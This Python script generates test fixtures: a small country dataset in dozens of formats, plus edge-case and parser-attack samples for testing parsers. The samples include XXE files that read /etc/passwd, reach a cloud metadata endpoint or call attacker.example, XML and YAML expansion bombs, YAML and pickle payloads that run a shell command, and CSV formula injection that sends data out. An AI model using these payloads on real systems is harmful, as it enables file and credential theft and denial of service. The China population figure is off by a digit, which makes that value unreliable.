#!/usr/bin/env -S uv run --script
# /// script
# dependencies = ["pyyaml", "msgpack", "pyarrow", "fastavro", "h5py", "cbor2", "pymongo", "openpyxl", "odfpy"]
# ///
import configparser
import csv
import io
import json
import pickle
import sqlite3
import xml.etree.ElementTree as ET
from pathlib import Path

import msgpack
import pyarrow as pa
import pyarrow.parquet as pq
import yaml

out = Path(__file__).resolve().parent.parent

# The data is based on the top 5 countries by population
data = {
    'china': {
        'population': 135404000,
        'data_age': '2012-12-31',
        'languages': ['chinese', 'mongolian', 'tibetan', 'uyghur', 'zhuang'],
    },
    'india': {
        'population': 1210569573,
        'data_age': '2011-03-01',
        'languages': ['hindi', 'english'],
    },
    'usa': {
        'population': 316116000,
        'data_age': '2013-06-25',
        'languages': ['english',],
    },
    'indonesia': {
        'population': 237641326,
        'data_age': '2010-05-01',
        'languages': ['indonesian',],
    },
    'brazil': {
        'population': 193946886,
        'data_age': '2012-07-01',
        'languages': ['portuguese',],
    },
}

(out / 'countryinfo.json').write_text(json.dumps(data))
(out / 'countryinfo.yaml').write_text(yaml.dump(data))
(out / 'countryinfo.python_pickle').write_bytes(pickle.dumps(data))

with (out / 'countryinfo.csv').open('w', newline='') as fp:
    writer = csv.writer(fp)
    writer.writerow(['country', 'population', 'data_age', 'languages'])
    for country, info in data.items():
        writer.writerow([country, info['population'], info['data_age'], ';'.join(info['languages'])])

root = ET.Element('countries')
for country, info in data.items():
    el = ET.SubElement(root, 'country', name=country, population=str(info['population']), data_age=info['data_age'])
    for language in info['languages']:
        ET.SubElement(el, 'language').text = language
ET.indent(root)
ET.ElementTree(root).write(out / 'countryinfo.xml', encoding='utf-8', xml_declaration=True)

toml = ''
for country, info in data.items():
    languages = ', '.join(f'"{language}"' for language in info['languages'])
    toml += f'[{country}]\npopulation = {info["population"]}\ndata_age = {info["data_age"]}\nlanguages = [{languages}]\n\n'
(out / 'countryinfo.toml').write_text(toml.rstrip() + '\n')

ini = configparser.ConfigParser()
for country, info in data.items():
    ini[country] = {'population': str(info['population']), 'data_age': info['data_age'], 'languages': ','.join(info['languages'])}
buf = io.StringIO()
ini.write(buf)
(out / 'countryinfo.ini').write_text(buf.getvalue())

# Invalid on purpose: trailing comma, single quotes
(out / 'countryinfo_invalid.json').write_text(json.dumps(data, indent=2)[:-2] + ',\n  \'extra\': 1,\n}\n')
# Invalid on purpose: tab indentation, unclosed flow sequence
(out / 'countryinfo_invalid.yaml').write_text(yaml.dump(data).replace('  data_age', '\tdata_age', 1) + 'extra: [1, 2\n')

rows = [{'country': country, **info} for country, info in data.items()]
(out / 'countryinfo.ndjson').write_text(''.join(json.dumps(row) + '\n' for row in rows))
(out / 'countryinfo.msgpack').write_bytes(msgpack.packb(data))
pq.write_table(pa.Table.from_pylist(rows), out / 'countryinfo.parquet')

sqlite_path = out / 'countryinfo.sqlite'
sqlite_path.unlink(missing_ok=True)
with sqlite3.connect(sqlite_path) as db:
    db.execute('CREATE TABLE country (name TEXT PRIMARY KEY, population INTEGER NOT NULL, data_age TEXT NOT NULL)')
    db.execute('CREATE TABLE language (country TEXT NOT NULL REFERENCES country(name), name TEXT NOT NULL)')
    db.executemany('INSERT INTO country VALUES (?, ?, ?)', [(r['country'], r['population'], r['data_age']) for r in rows])
    db.executemany('INSERT INTO language VALUES (?, ?)', [(r['country'], language) for r in rows for language in r['languages']])
db.close()

edge = out / 'edge_case'
edge.mkdir(exist_ok=True)
depth = 10000
(edge / 'json_nested_10000_levels.json').write_text('[' * depth + ']' * depth + '\n')
(edge / 'json_nested_10000_levels_objects.json').write_text('{"a":' * depth + 'null' + '}' * depth + '\n')
(edge / 'json_duplicate_keys.json').write_text('{"key": "first", "key": "second"}\n')
(edge / 'json_big_numbers.json').write_text(
    '{\n'
    '  "int64_max_plus_1": 9223372036854775808,\n'
    '  "uint64_max_plus_1": 18446744073709551616,\n'
    '  "float64_unsafe_int": 9007199254740993,\n'
    '  "many_digits": 123456789012345678901234567890123456789012345678901234567890,\n'
    '  "float_overflow": 1e400,\n'
    '  "float_underflow": 1e-400,\n'
    '  "negative_zero": -0.0,\n'
    '  "precision": 0.1000000000000000055511151231257827\n'
    '}\n'
)
(edge / 'json_unicode_escapes.json').write_text(
    '{"lone_surrogate": "\\ud800", "pair": "\\ud83d\\ude00", "nul": "a\\u0000b", "bom_key\\ufeff": 1}\n'
)
(edge / 'yaml_norway_problem.yaml').write_text('countries: [NO, SE, DK]\nversion: 1.10\nport: 22:22\noctal: 0755\nanswer: yes\n')

# More formats of the same data

import datetime
import plistlib

import bson
import cbor2
import fastavro
import h5py
import pyarrow.feather as feather
import pyarrow.orc as orc
from odf.opendocument import OpenDocumentSpreadsheet
from odf.table import Table, TableCell, TableRow
from odf.text import P
from openpyxl import Workbook

table = pa.Table.from_pylist(rows)
orc.write_table(table, out / 'countryinfo.orc')
feather.write_feather(table, out / 'countryinfo.feather')
with pa.OSFile(str(out / 'countryinfo.arrow'), 'wb') as sink, pa.ipc.new_file(sink, table.schema) as writer:
    writer.write_table(table)
with pa.OSFile(str(out / 'countryinfo.arrows'), 'wb') as sink, pa.ipc.new_stream(sink, table.schema) as writer:
    writer.write_table(table)

schema = {
    'type': 'record', 'name': 'Country', 'namespace': 'testfiles.countryinfo',
    'fields': [
        {'name': 'country', 'type': 'string'},
        {'name': 'population', 'type': 'long'},
        {'name': 'data_age', 'type': 'string'},
        {'name': 'languages', 'type': {'type': 'array', 'items': 'string'}},
    ],
}
(out / 'countryinfo.avsc').write_text(json.dumps(schema, indent=2) + '\n')
with (out / 'countryinfo.avro').open('wb') as fp:
    fastavro.writer(fp, fastavro.parse_schema(schema), rows, sync_marker=b'test_files_sync_')

h5_path = out / 'countryinfo.h5'
h5_path.unlink(missing_ok=True)
with h5py.File(h5_path, 'w', track_order=True) as h5:
    for row in rows:
        group = h5.create_group(row['country'])
        group.attrs['data_age'] = row['data_age']
        group.create_dataset('population', data=row['population'])
        group.create_dataset('languages', data=row['languages'], dtype=h5py.string_dtype())

(out / 'countryinfo.cbor').write_bytes(cbor2.dumps(data))
(out / 'countryinfo.bson').write_bytes(bson.encode(data))
(out / 'countryinfo.plist').write_bytes(plistlib.dumps(data))
(out / 'countryinfo_binary.plist').write_bytes(plistlib.dumps(data, fmt=plistlib.FMT_BINARY))


def protobuf_varint(value):
    encoded = bytearray()
    while value > 0x7F:
        encoded.append(value & 0x7F | 0x80)
        value >>= 7
    encoded.append(value)
    return bytes(encoded)


def protobuf_string(number, value):
    value = value.encode() if isinstance(value, str) else value
    return protobuf_varint(number << 3 | 2) + protobuf_varint(len(value)) + value


# ListCountriesResponse from cloud_native/api/countryinfo.proto
response = b''
for row in rows:
    country = protobuf_string(1, row['country']) + protobuf_varint(2 << 3) + protobuf_varint(row['population'])
    country += protobuf_string(3, row['data_age']) + b''.join(protobuf_string(4, language) for language in row['languages'])
    response += protobuf_string(1, country)
(out / 'countryinfo.pb').write_bytes(response)

json5 = '// JSON5: comments, unquoted keys, single quotes, trailing commas, hex\n{\n'
for row in rows:
    languages = ', '.join(f"'{language}'" for language in row['languages'])
    json5 += f"  {row['country']}: {{\n    population: {row['population']},\n    population_hex: {row['population']:#x},\n    data_age: '{row['data_age']}',\n    languages: [{languages},],\n  }},\n"
(out / 'countryinfo.json5').write_text(json5 + '}\n')
jsonc = json.dumps(data, indent=2).replace('{\n', '{\n  // JSONC: comments and trailing commas\n', 1)
(out / 'countryinfo.jsonc').write_text(jsonc.replace(']\n  }\n}', '],\n  },\n}') + '\n')

hcl = ''
for row in rows:
    languages = ', '.join(f'"{language}"' for language in row['languages'])
    hcl += f'country "{row["country"]}" {{\n  population = {row["population"]}\n  data_age   = "{row["data_age"]}"\n  languages  = [{languages}]\n}}\n\n'
(out / 'countryinfo.hcl').write_text(hcl.rstrip() + '\n')
properties = '# Java properties\n'
for row in rows:
    properties += f"{row['country']}.population={row['population']}\n{row['country']}.data_age={row['data_age']}\n{row['country']}.languages={','.join(row['languages'])}\n"
(out / 'countryinfo.properties').write_text(properties)
edn = '{' + '\n '.join(
    f':{row["country"]} {{:population {row["population"]} :data-age #inst "{row["data_age"]}" :languages [{" ".join(chr(34) + language + chr(34) for language in row["languages"])}]}}'
    for row in rows
) + '}\n'
(out / 'countryinfo.edn').write_text(edn)

header = ['country', 'population', 'data_age', 'languages']
workbook = Workbook()
sheet = workbook.active
sheet.title = 'countryinfo'
sheet.append(header)
for row in rows:
    sheet.append([row['country'], row['population'], datetime.date.fromisoformat(row['data_age']), ', '.join(row['languages'])])
sheet.append(['total', '=SUM(B2:B6)'])
workbook.properties.created = workbook.properties.modified = datetime.datetime(2013, 6, 24)
workbook.save(out / 'countryinfo.xlsx')

ods = OpenDocumentSpreadsheet()
ods_table = Table(name='countryinfo')
for values in [header] + [[row['country'], str(row['population']), row['data_age'], ', '.join(row['languages'])] for row in rows]:
    table_row = TableRow()
    for value in values:
        cell = TableCell()
        cell.addElement(P(text=value))
        table_row.addElement(cell)
    ods_table.addElement(table_row)
ods.spreadsheet.addElement(ods_table)
ods.save(str(out / 'countryinfo.ods'))

# Parser attacks and edge cases. The XML/YAML bombs are small on disk and expand on parse.

(edge / 'xml_xxe_local_file.xml').write_text(
    '<?xml version="1.0"?>\n<!DOCTYPE country [\n  <!ENTITY xxe SYSTEM "file:///etc/passwd">\n]>\n<country name="&xxe;"/>\n'
)
(edge / 'xml_xxe_ssrf_cloud_metadata.xml').write_text(
    '<?xml version="1.0"?>\n<!DOCTYPE country [\n  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">\n]>\n<country name="&xxe;"/>\n'
)
(edge / 'xml_xxe_parameter_entity_oob.xml').write_text(
    '<?xml version="1.0"?>\n<!DOCTYPE country [\n  <!ENTITY % remote SYSTEM "http://attacker.example/evil.dtd">\n  %remote;\n]>\n<country/>\n'
)
(edge / 'xml_xinclude.xml').write_text(
    '<?xml version="1.0"?>\n<country xmlns:xi="http://www.w3.org/2001/XInclude">\n  <xi:include href="file:///etc/passwd" parse="text"/>\n</country>\n'
)
laughs = '<?xml version="1.0"?>\n<!DOCTYPE lolz [\n  <!ENTITY lol0 "lol">\n'
for level in range(1, 10):
    laughs += f'  <!ENTITY lol{level} "' + f'&lol{level - 1};' * 10 + '">\n'
(edge / 'xml_billion_laughs.xml').write_text(laughs + ']>\n<lolz>&lol9;</lolz>\n')
(edge / 'xml_quadratic_blowup.xml').write_text(
    '<?xml version="1.0"?>\n<!DOCTYPE kaboom [\n  <!ENTITY a "' + 'x' * 50000 + '">\n]>\n<kaboom>' + '&a;' * 50000 + '</kaboom>\n'
)
bomb = 'a: &a ["lol","lol","lol","lol","lol","lol","lol","lol","lol"]\n'
for level, name in enumerate('bcdefghi'):
    previous = 'abcdefghi'[level]
    bomb += f'{name}: &{name} [' + ','.join([f'*{previous}'] * 9) + ']\n'
(edge / 'yaml_billion_laughs.yaml').write_text(bomb)
(edge / 'yaml_python_object_tag.yaml').write_text("# yaml.unsafe_load runs this\nexploit: !!python/object/apply:os.system ['echo test_files yaml code execution']\n")


class EchoOnUnpickle:
    def __reduce__(self):
        import os
        return os.system, ('echo test_files pickle code execution',)


(edge / 'python_pickle_code_execution_echo.pickle').write_bytes(pickle.dumps(EchoOnUnpickle(), protocol=4))

csv_edges = {
    'csv_formula_injection.csv': 'name,comment\nalice,"=HYPERLINK(""http://attacker.example/?""&A2,""click"")"\nbob,=1+1\ncarol,"=cmd|\' /C calc\'!A0"\ndave,+SUM(1+1)\neve,-2+3\nmallory,@SUM(1+1)\ntrent,"\t=1+1"\n',
    'csv_quoted_newlines_and_quotes.csv': 'country,note\nnorway,"line one\nline two"\nsweden,"she said ""hej"""\ndenmark,"comma, inside"\n',
    'csv_semicolon_decimal_comma.csv': 'land;areal_km2;tetthet\nnorge;385207,0;14,6\nsverige;450295,0;25,4\n',
    'csv_ragged_rows.csv': 'a,b,c\n1,2\n1,2,3,4\n\n1,2,3\n',
    'csv_empty_and_null_values.csv': 'country,population,note\nchina,,\nindia,NULL,null\nusa,"",NA\nbrazil,NaN,N/A\n',
    'csv_no_header.csv': 'china,135404000\nindia,1210569573\n',
    'csv_duplicate_headers.csv': 'name,name,name\na,b,c\n',
    'csv_leading_zeros_and_dates.csv': 'zip,phone,gene,date\n0150,004712345678,MARCH1,1/2/2013\n',
}
for name, text in csv_edges.items():
    (edge / name).write_text(text)
(edge / 'csv_utf8_bom.csv').write_bytes('﻿country,population\nnorge,5000000\n'.encode())
(edge / 'csv_crlf_line_endings.csv').write_bytes(b'country,population\r\nnorway,5000000\r\nsweden,10000000\r\n')
(edge / 'tsv_tab_separated.tsv').write_text('country\tpopulation\tlanguages\nchina\t135404000\tchinese, mongolian\n')
